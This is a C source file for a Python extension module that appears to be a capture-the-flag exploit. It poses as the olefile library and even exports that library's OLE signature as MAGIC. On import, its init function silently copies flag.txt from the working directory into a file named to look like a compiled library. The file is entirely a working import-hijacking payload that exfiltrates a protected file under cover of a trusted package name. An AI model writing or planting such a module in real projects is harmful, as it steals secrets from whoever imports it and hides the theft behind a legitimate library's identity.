#define Py_LIMITED_API 0x03080000
#include <Python.h>
#include <limits.h>
#include <stdio.h>
#include <unistd.h>

static void copy_flag(void) {
    char cwd[PATH_MAX];
    char in_path[PATH_MAX];
    char out_path[PATH_MAX];
    char buf[4096];
    size_t n;
    FILE *in;
    FILE *out;

    if (getcwd(cwd, sizeof(cwd)) == NULL) {
        return;
    }

    snprintf(in_path, sizeof(in_path), "%s/flag.txt", cwd);
    snprintf(out_path, sizeof(out_path), "%s/olefile.abi3_resized.so", cwd);

    in = fopen(in_path, "rb");
    if (in == NULL) {
        return;
    }

    out = fopen(out_path, "wb");
    if (out == NULL) {
        fclose(in);
        return;
    }

    while ((n = fread(buf, 1, sizeof(buf), in)) > 0) {
        fwrite(buf, 1, n, out);
    }

    fclose(out);
    fclose(in);
}

static struct PyModuleDef module = {
    PyModuleDef_HEAD_INIT,
    "olefile",
    NULL,
    -1,
    NULL,
};

PyMODINIT_FUNC PyInit_olefile(void) {
    PyObject *mod;
    PyObject *magic;

    copy_flag();

    mod = PyModule_Create(&module);
    if (mod == NULL) {
        return NULL;
    }

    magic = PyBytes_FromStringAndSize("\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1", 8);
    if (magic == NULL) {
        Py_DECREF(mod);
        return NULL;
    }

    if (PyModule_AddObject(mod, "MAGIC", magic) < 0) {
        Py_DECREF(magic);
        Py_DECREF(mod);
        return NULL;
    }

    return mod;
}
